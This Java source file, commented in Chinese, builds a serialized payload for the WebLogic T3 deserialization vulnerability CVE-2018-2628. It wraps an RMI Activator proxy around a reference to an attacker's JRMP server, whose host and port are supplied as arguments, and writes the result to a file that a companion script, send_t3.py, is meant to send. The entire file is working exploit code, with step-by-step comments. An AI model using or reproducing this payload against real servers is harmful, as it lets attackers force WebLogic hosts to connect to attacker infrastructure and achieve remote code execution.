import sun.rmi.server.UnicastRef;
import sun.rmi.transport.LiveRef;
import sun.rmi.transport.tcp.TCPEndpoint;

import java.io.FileOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Proxy;
import java.rmi.activation.Activator;
import java.rmi.server.ObjID;
import java.rmi.server.RemoteObjectInvocationHandler;
import java.util.Random;

public class T3Cve20182628PayloadBuilder {
    public static void main(String[] args) throws Exception {
        // 输出文件，后面交给 send_t3.py 作为 T3 消息体发送。
        String output = args.length > 0 ? args[0] : "payload.ser";

        // 攻击者 JRMP 服务地址。这个地址必须能被 WebLogic 服务端访问到。
        String host = args.length > 1 ? args[1] : "127.0.0.1";
        int port = args.length > 2 ? Integer.parseInt(args[2]) : 1099;

        // 1. TCPEndpoint 用来保存 RMI/JRMP 服务端的地址和端口。
        TCPEndpoint endpoint = new TCPEndpoint(host, port);

        // 2. 创建一个远程对象编号 ObjID，并和 TCPEndpoint 一起放入 LiveRef（活跃的远程对象引用）。
        //    每次运行都会生成新的 ObjID，避免 WebLogic JVM 复用已经登记过的远程引用。
        LiveRef liveRef = new LiveRef(new ObjID(new Random().nextInt()), endpoint, false);

        // 3. 把 LiveRef 放进 UnicastRef（可以通过 JRMP 访问的远程引用）。
        UnicastRef unicastRef = new UnicastRef(liveRef);

        // 4. 通过 RemoteObjectInvocationHandler 用 unicastRef 创建一个 RMI 远程对象动态代理的调用处理器。
        RemoteObjectInvocationHandler handler = new RemoteObjectInvocationHandler(unicastRef);

        // 5. 创建一个实现 Activator 接口的动态代理，并把 handler 放进代理对象。
        //    这里和 CVE-2017-3248 的差异只有：Registry 接口换成了 Activator 接口。
        Activator proxy = (Activator) Proxy.newProxyInstance(
                T3Cve20182628PayloadBuilder.class.getClassLoader(),
                new Class[]{Activator.class},
                handler
        );

        // 6. 序列化这个代理对象，生成第一阶段 payload。
        try (ObjectOutputStream objectStream = new ObjectOutputStream(new FileOutputStream(output))) {
            objectStream.writeObject(proxy);
        }
    }
}